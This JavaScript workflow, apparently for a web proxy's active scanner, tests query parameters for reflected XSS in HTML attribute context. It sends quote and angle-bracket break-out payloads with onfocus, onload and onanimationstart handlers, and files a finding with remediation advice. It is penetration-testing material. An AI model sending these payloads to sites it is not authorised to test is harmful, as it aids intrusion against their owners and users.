/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XSS Variant: HTML Attribute Context
 * ============================================================================
 *  WHAT IT DOES
 *    Tests reflection that lands INSIDE an HTML attribute value (e.g.
 *    value="REFLECTED"). Injects quote-and-event-handler break-outs and reports
 *    which one escapes the attribute un-encoded — the exact variant you then
 *    weaponise.
 *
 *  VARIANT FOCUS: attribute break-out  (" ' > autofocus onfocus= ...)
 *
 *  HOW TO RUN  (ACTIVE — right-click a request)
 *    Right-click request -> Run workflow -> this. Build: Active Start -> Javascript -> Active End.
 *  ⚠ Authorised targets only. Benign canaries.
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  const mark = "ax" + rid;
  // Payloads that only "win" if the quote/angle-bracket survives un-encoded.
  const payloads = [
    `${mark}" autofocus onfocus=alert(${rid}) x="`,
    `${mark}' autofocus onfocus=alert(${rid}) x='`,
    `${mark}"><svg onload=alert(${rid})>`,
    `${mark}'><svg onload=alert(${rid})>`,
    `${mark}" style=animation-name:x onanimationstart=alert(${rid}) "`,
  ];
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("Attribute XSS: no query params; adapt for body/path."); return; }
  const send = async (name, pl) => {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean);
    let done = false;
    const q = parts.map((p) => { const n = p.split("=")[0]; if (n === name) { done = true; return n + "=" + encodeURIComponent(pl); } return p; });
    if (!done) q.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(q.join("&")); } catch (e) { try { spec.setPath(request.getPath() + "?" + q.join("&")); } catch (e2) {} }
    return sdk.requests.send(spec);
  };
  let hit = false;
  for (const name of params) for (const pl of payloads) {
    let res; try { res = await send(name, pl); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    if (body && body.indexOf(pl) !== -1) {
      hit = true;
      sdk.console.log(`[XSS/attr] param "${name}" escapes attribute: ${pl}`);
      await sdk.findings.create({ title: `XSS (attribute context) — "${name}"`, description: `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) reflected an attribute break-out un-encoded:\n  ${pl}\nConfirm execution in a browser. Fix: encode " ' > inside attribute values + CSP. See payloads/xss/.`, reporter: "Active: XSS Attribute Context", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("Attribute XSS: no un-encoded attribute break-out (quotes likely encoded). Try payloads/xss/waf-bypass.txt.");
}
